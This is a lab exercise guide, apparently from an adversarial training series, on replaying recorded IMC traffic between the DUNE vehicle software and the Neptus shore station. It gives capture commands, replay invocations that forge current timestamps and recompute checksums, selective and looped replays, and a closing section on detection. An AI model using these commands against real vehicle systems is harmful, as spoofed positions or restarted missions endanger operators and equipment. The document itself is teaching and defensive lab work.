# 06 — Replay attacks

## Real-world threat

Record legitimate IMC traffic during a mission, then retransmit it
later. The shore station sees the vehicle at its old position (a
"position freeze"), or old PlanControl messages restart a completed
mission.

IMC has no sequence numbers, no nonces, and no replay protection.
A replayed packet is structurally identical to a legitimate one.


## Phase 1 — capture

Record a few minutes of normal operation from the Proxmox host:

```bash
ssh proxmox 'tcpdump -i vmbr1 -w /srv/lab-data/captures/replay-source.pcap \
  udp port 6002 -c 2000'
```

Let DUNE and Neptus run normally while capturing.

Copy to the attack host (shore VM or laptop):

```bash
scp proxmox:/srv/lab-data/captures/replay-source.pcap .
```


## Phase 2 — stop the real vehicle

```bash
ssh vehicle-1 'sudo systemctl stop dune'
```

Neptus loses contact after ~30s (heartbeat timeout).


## Phase 3 — replay

Basic replay (preserves original timing):

```bash
cd adversarial/scripts
python3 replay.py replay-source.pcap --target 10.10.10.10:6002
```

Neptus shows the vehicle back online, at its old position, following
the old trajectory. The vehicle is actually powered off.


## Replay with updated timestamps

IMC timestamps are inside the header (bytes 6-13, fp64 Unix epoch).
If the shore checks timestamps against wall clock, old timestamps
give away the replay. Fix:

```bash
python3 replay.py replay-source.pcap --target 10.10.10.10:6002 \
  --update-timestamps
```

The script rewrites each packet's IMC timestamp to the current time
and recomputes the CRC-16. The shore sees fresh-looking packets.


## Selective replay

Replay only EstimatedState (mgid 350) to freeze the displayed
position while letting the real Heartbeat flow resume:

```bash
python3 replay.py replay-source.pcap --target 10.10.10.10:6002 \
  --mgid 350 --update-timestamps
```


## Speed control

Replay at double speed (compresses 5 minutes into 2.5):

```bash
python3 replay.py replay-source.pcap --target 10.10.10.10:6002 \
  --speed 2.0
```

Loop indefinitely:

```bash
python3 replay.py replay-source.pcap --target 10.10.10.10:6002 \
  --loop --update-timestamps
```


## Concurrent replay (while vehicle is running)

Don't stop DUNE. Replay old traffic alongside the real stream:

```bash
python3 replay.py replay-source.pcap --target 10.10.10.10:6002 \
  --update-timestamps --loop
```

Neptus now receives two streams of EstimatedState for the same
vehicle. It displays whichever arrived last — the position jumps
erratically between real and replayed locations.


## Observe

Wireshark on the host bridge:

```
imc.mgid == 350
```

With `--update-timestamps` off: the IMC timestamp field shows times
from the original capture (minutes or hours in the past). With
it on: timestamps look current, but the positions repeat a pattern.

Compare packet rate: normal EstimatedState is ~1/s. During replay
it doubles to ~2/s.


## Detection

- IMC timestamp vs. reception time (stale timestamps = obvious replay)
- With updated timestamps: position trajectory repeats exactly
  (no sensor noise variation)
- Message rate anomaly (doubled rate for the same source address)
- Cryptographic nonces or sequence numbers would prevent this
  entirely, but IMC has neither
